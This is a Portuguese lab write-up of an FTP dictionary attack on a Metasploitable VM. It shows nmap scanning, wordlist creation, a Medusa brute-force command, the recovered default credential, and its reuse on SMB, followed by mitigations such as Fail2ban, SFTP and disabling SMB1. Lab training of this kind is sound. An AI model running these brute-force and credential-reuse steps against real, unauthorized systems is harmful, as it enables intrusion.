# Documentação de Ataque de Força Bruta em FTP e Reutilização de Credenciais

> **Aviso:** Este documento registra testes realizados em ambiente controlado de laboratório (Kali Linux contra máquina alvo Metasploitable na rede local) com fins exclusivamente educacionais e de conscientização em segurança defensiva.

---

## Sumário

1. [Ambiente e Escopo](#ambiente-e-escopo)
2. [Reconhecimento e Enumeração](#reconhecimento-e-enumeração)
3. [Preparação das Wordlists](#preparação-das-wordlists)
4. [Exploração e Validação de Acesso](#exploração-e-validação-de-acesso)
5. [Vulnerabilidades e Riscos Identificados](#vulnerabilidades-e-riscos-identificados)
6. [Sugestões de Prevenção e Mitigação](#sugestões-de-prevenção-e-mitigação)

---

## Ambiente e Escopo

- **Atacante:** `vinicius@kali` (Kali Linux)
- **Alvo:** `192.168.56.101` (Metasploitable em Oracle VirtualBox)
- **Protocolo principal analisado:** FTP (porta `21/tcp`)
- **Impacto secundário observado:** Reutilização de credenciais no serviço SMB (portas `139/tcp` e `445/tcp`)

---

## Reconhecimento e Enumeração

### 1. Teste de Conectividade (ICMP)

Foi verificada a conectividade com o host alvo utilizando `ping`:

```bash
ping -c 3 192.168.56.101
```

O alvo respondeu aos 3 pacotes enviados com `0%` de perda (`ttl=64`).

![Teste de conectividade ICMP com ping](../Imagens/1.png)

### 2. Varredura de Portas e Serviços (Nmap)

Em seguida, foi executado o `nmap` com detecção de versão (`-sV`) nas portas `21,22,80,445,139`:

```bash
nmap -sV -p 21,22,80,445,139 192.168.56.101
```

| Porta | Estado | Serviço | Versão Identificada |
| :--- | :--- | :--- | :--- |
| `21/tcp` | `open` | `ftp` | `vsftpd 2.3.4` |
| `22/tcp` | `open` | `ssh` | `OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)` |
| `80/tcp` | `open` | `http` | `Apache httpd 2.2.8 ((Ubuntu) DAV/2)` |
| `139/tcp` | `open` | `netbios-ssn` | `Samba smbd 3.X - 4.X (workgroup: WORKGROUP)` |
| `445/tcp` | `open` | `netbios-ssn` | `Samba smbd 3.X - 4.X (workgroup: WORKGROUP)` |

![Resultado da varredura Nmap](2.png)

---

## Preparação das Wordlists

Foram criados dois arquivos de lista simples para o ataque de dicionário:

- **`users.txt`** contendo `user`, `msfadmin`, `admin` e `root`:

```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
```

![Criação da lista de usuários users.txt](3.png)

- **`pass.txt`** contendo `123456`, `password`, `qwerty` e `msfadmin`:

```bash
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
```

![Criação da lista de senhas pass.txt](4.png)

---

## Exploração e Validação de Acesso

### 1. Ataque de Dicionário no FTP com Medusa

Utilizando o **Medusa v2.3** com 6 threads simultâneas (`-t 6`), foram testadas as combinações de `users.txt` e `pass.txt` contra o módulo `ftp`:

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
```

O serviço não impôs bloqueio ou limitação de tentativas, permitindo a descoberta da credencial válida:

```text
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

![Execução do Medusa descobrindo credenciais válidas no FTP](5.png)

### 2. Validação do Acesso FTP

As credenciais obtidas foram confirmadas com uma conexão manual via cliente `ftp`:

```bash
ftp 192.168.56.101
```

Após informar usuário e senha `msfadmin`, o servidor retornou `230 Login successful.`, concedendo acesso à sessão `ftp>`.

![Login bem-sucedido no servidor FTP](6.png)

### 3. Reutilização de Credenciais no SMB

Para verificar se a mesma senha era compartilhada entre serviços, foi executado o `smbclient` listando os compartilhamentos (`-L`):

```bash
smbclient -L //192.168.56.101 -U msfadmin
```

*(Uma tentativa anterior com o usuário digitado incorretamente como `msadmin` falhou com `NT_STATUS_LOGON_FAILURE`.)*

Com o usuário `msfadmin`, a autenticação foi aceita via **SMB1** no servidor `Samba 3.0.20-Debian`, expondo os compartilhamentos `print$`, `tmp`, `opt`, `IPC$`, `ADMIN$` e `msfadmin` (`Home Directories`).

![Enumeração de compartilhamentos SMB com as mesmas credenciais](7.png)

---

## Vulnerabilidades e Riscos Identificados

1. **Credenciais fracas e padrão:** Usuário e senha idênticos (`msfadmin:msfadmin`), facilmente adivinhados em ataques de dicionário.
2. **Ausência de proteção contra força bruta:** O servidor FTP permitiu múltiplas tentativas paralelas consecutivas sem bloqueio de IP ou atraso progressivo.
3. **Uso de FTP sem criptografia:** O protocolo FTP tradicional trafega usuário, senha e arquivos em texto claro, expondo credenciais a interceptação na rede (sniffing).
4. **Reutilização de credenciais entre serviços:** A mesma senha comprometida no FTP também concedeu acesso ao serviço SMB, ampliando a superfície de impacto.
5. **Serviços e protocolos legados/vulneráveis:** Presença de versões antigas (`vsftpd 2.3.4`, `Samba 3.0.20-Debian`) e suporte a `SMB1` habilitado.

---

## Sugestões de Prevenção e Mitigação

### 1. Política de Senhas e Gestão de Contas
- Substituir imediatamente senhas padrão e proibir senhas iguais ao nome de usuário ou presentes em listas comuns.
- Exigir senhas longas, complexas e únicas por serviço, utilizando gerenciadores de senhas ou autenticação baseada em chaves (quando aplicável).
- Desabilitar ou remover contas de teste/padrão em ambientes de produção.

### 2. Proteção contra Força Bruta (Rate Limiting e Bloqueio)
- Implementar ferramentas como **Fail2ban** para monitorar logs de autenticação e bloquear automaticamente IPs após determinado número de falhas consecutivas.
- Configurar limites de conexão e tentativas no próprio daemon FTP (ou firewall), além de adicionar atraso entre tentativas falhas.

### 3. Substituição do FTP por Protocolos Seguros
- Desativar o FTP em texto claro sempre que possível e migrar para **SFTP** (sobre SSH) ou **FTPS** (FTP sobre TLS).
- No caso de SFTP, priorizar autenticação por **chave pública SSH** e desabilitar login por senha e acesso direto do usuário `root`.

### 4. Segmentação de Credenciais e Princípio do Menor Privilégio
- Evitar o compartilhamento de contas locais entre múltiplos serviços (FTP, SMB, SSH).
- Restringir diretórios acessíveis (ex.: `chroot` no FTP/SFTP) e limitar permissões de leitura/escrita apenas ao estritamente necessário.

### 5. Atualização de Software e Hardening de Rede
- Manter serviços atualizados (evitando versões conhecidamente vulneráveis como `vsftpd 2.3.4` e `Samba 3.0.20`).
- Desativar protocolos obsoletos como **SMBv1** (`SMB1`), exigindo **SMBv2/SMBv3** com assinatura/criptografia habilitada.
- Utilizar regras de firewall para restringir o acesso às portas `21`, `139` e `445` apenas a endereços IP ou sub-redes autorizadas (ou via VPN).

### 6. Monitoramento e Detecção
- Centralizar e monitorar logs de autenticação (`/var/log/auth.log`, `/var/log/vsftpd.log`, logs do Samba) para detectar picos de falhas de login (`NT_STATUS_LOGON_FAILURE`, erros `530 Login incorrect`) em tempo real.

